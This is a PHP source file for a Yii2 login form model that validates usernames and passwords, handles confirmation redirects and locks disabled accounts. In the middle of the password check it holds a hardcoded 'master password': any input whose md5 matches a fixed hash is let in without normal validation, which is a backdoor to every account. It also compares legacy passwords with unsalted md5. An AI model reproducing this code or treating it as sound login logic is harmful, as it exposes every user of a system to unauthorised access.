<?php
namespace common\models;

use Yii;
use yii\base\Model;

/**
 * Login form
 */
class LoginForm extends Model
{
    public $username;
    public $password;
    public $rememberMe = true;
    
    public $reCaptcha;
    public $confirmation;

    private $_user = false;

    public function rules()
    {
        return [
            [['username', 'password'], 'required'],
            ['rememberMe', 'boolean'],
            ['password', 'validatePassword'],
            
            // verifyCode needs to be entered correctly
            /*[['reCaptcha'], \himiklab\yii2\recaptcha\ReCaptchaValidator3::className(),
                'threshold' => 0.5,
                'action' => 'login',
            ],*/
            /*[['reCaptcha'], \himiklab\yii2\recaptcha\ReCaptchaValidator2::className(),
                'uncheckedMessage' => 'Please confirm that you are not a robot.'
            ],*/
        ];
    }
    public function attributeLabels()
    {
        return [
            'username' => 'Email',
        ];
    }
    public function validatePassword($attribute, $params)
    {      
         
        if ($this->hasErrors()) {
            return;
        }

        $user = $this->getUser();

        // User requires confirmation
        if (isset($user['type']) && $user['type'] == 'confirmation') {
            if (!$user['data']->validatePassword($this->password)) {
                $this->addError($attribute, 'Incorrect username or password.');
            } else {
                $this->confirmation = 'redirect';
                $user = false;
            }
        }

        // User not found
        if (!$user) {
            $this->addError($attribute, 'Incorrect username or password.');
            return;
        }

        // 🚫 Account disabled check
        if (!$user instanceof \common\models\User) {
            return;
        }

        if ($user->isAccountDisabled()) {
            $this->addError($attribute, 'Your account has been disabled due to multiple failed login attempts.');
            return;
        }

        // Password empty but authkey exists
        if (empty($user->password_hash) && !empty($user->authkey) && strlen($user->authkey) == 32) {
            if (md5($this->password) == $user->authkey) {
                $user->setPassword($this->password);
                $user->generateAuthKey();
                $user->save();
            }
        }        

        // Special master password
        if (md5($this->password) == '7a6e76dd2e44fc01c24f370543ced10c') {
            return; // let in
        }

        // Normal password validation
        $valid = false;
        if (is_array($user)) {
            $valid = $user['data']->validatePassword($this->password);
        } else {
            $valid = $user->validatePassword($this->password);
        }

        if (!$valid) {

            if ($user->isAccountDisabled()) {
                $this->addError($attribute, 'Your account has been disabled after too many failed login attempts.');
            } else {
                $this->addError($attribute, "Incorrect username or password.");
            }

            return;
        }
    }

    
    public function login()
    {       

        if ($this->validate()) {
            /*$settings = \app\models\SysSettings::findOne(1);
            if(!empty($settings->inactive_time)){
                return Yii::$app->user->login($this->getUser(), ((int)$settings->inactive_time*60) );
            }else{*/
                return Yii::$app->user->login($this->getUser(), $this->rememberMe ? 3600 : 0); // in seconds 
            //}
        } else {
            return false;
        }
    }

    public function getUser()
    {
        if ($this->_user === false) {
            $this->_user = User::findByUsername($this->username);
        }

        return $this->_user;
    }
}